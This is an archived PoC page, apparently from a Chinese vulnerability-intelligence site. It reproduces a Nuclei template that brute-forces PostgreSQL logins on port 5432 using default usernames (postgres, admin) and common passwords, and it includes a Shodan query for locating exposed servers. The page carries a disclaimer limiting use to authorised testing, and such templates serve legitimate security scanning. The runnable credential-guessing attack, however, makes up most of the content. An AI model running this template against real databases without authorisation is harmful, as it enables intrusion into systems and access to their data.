---
title: 'postgres-default-logins: Postgres - Default Logins'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Postgres
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/postgres-default-logins.yaml
biupoc_url: https://poc.biu.life/ti/T6sz1y7GoTtEjWSDJucnd7FrDWirBGl9-YIGDAgmOyVIFqt74OHxahQQdiojBwV5XaOdmYCV6aw_xfHOXQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/postgres-default-logins.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11586
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/netbiosX/Default-Credentials/blob/master/PostgreSQL-Default-Password-List.md
---

# postgres-default-logins: Postgres - Default Logins

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T6sz1y7GoTtEjWSDJucnd7FrDWirBGl9-YIGDAgmOyVIFqt74OHxahQQdiojBwV5XaOdmYCV6aw_xfHOXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Postgres
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Postgres service was accessed with easily guessed credentials.

## PoC

```yaml
id: postgres-default-logins

info:
  name: Postgres - Default Logins
  author: Ice3man
  severity: high
  description: |
    Postgres service was accessed with easily guessed credentials.
  metadata:
    max-request: 9
    shodan-query: port:5432
  tags: js,postgresql,default-login,network,vuln

javascript:
  - pre-condition: |
      var m = require("nuclei/postgres");
      var c = m.PGClient();
      c.IsPostgres(Host, Port);
    code: |
      var m = require("nuclei/postgres");
      var c = m.PGClient();
      c.Connect(Host, Port, User, Pass);
    args:
      Host: "{{Host}}"
      Port: "5432"
      User: "{{usernames}}"
      Pass: "{{passwords}}"
    attack: clusterbomb
    payloads:
      usernames:
        - "postgres"
        - "admin"
      passwords:
        - "password"
        - "secret"
        - "admin"
        - "postgres"
    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "response == true"
          - "success == true"
        condition: and
# digest: 490a0046304402202cb0b8f05802fb49e6e7c08dd8e5b05872ca291e07ad4c869f8b03b0dd190ef70220570c1e6b77882f5a01fdae30ad4bc4c579fca5d67f057a02bc3f1f45b6263649:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_postgres-default-logins-postgres-default-logins.yaml`](../../pocs/2025/2025_postgres-default-logins-postgres-default-logins.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/default-logins/postgres-default-logins.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/11586
- https://github.com/projectdiscovery/nuclei-templates/issues/9342
- https://projectdiscovery.io/blog/nuclei-templates-v9-8-0-a-leap-forward-in-network-security-scanning
- https://github.com/netbiosX/Default-Credentials/blob/master/PostgreSQL-Default-Password-List.md
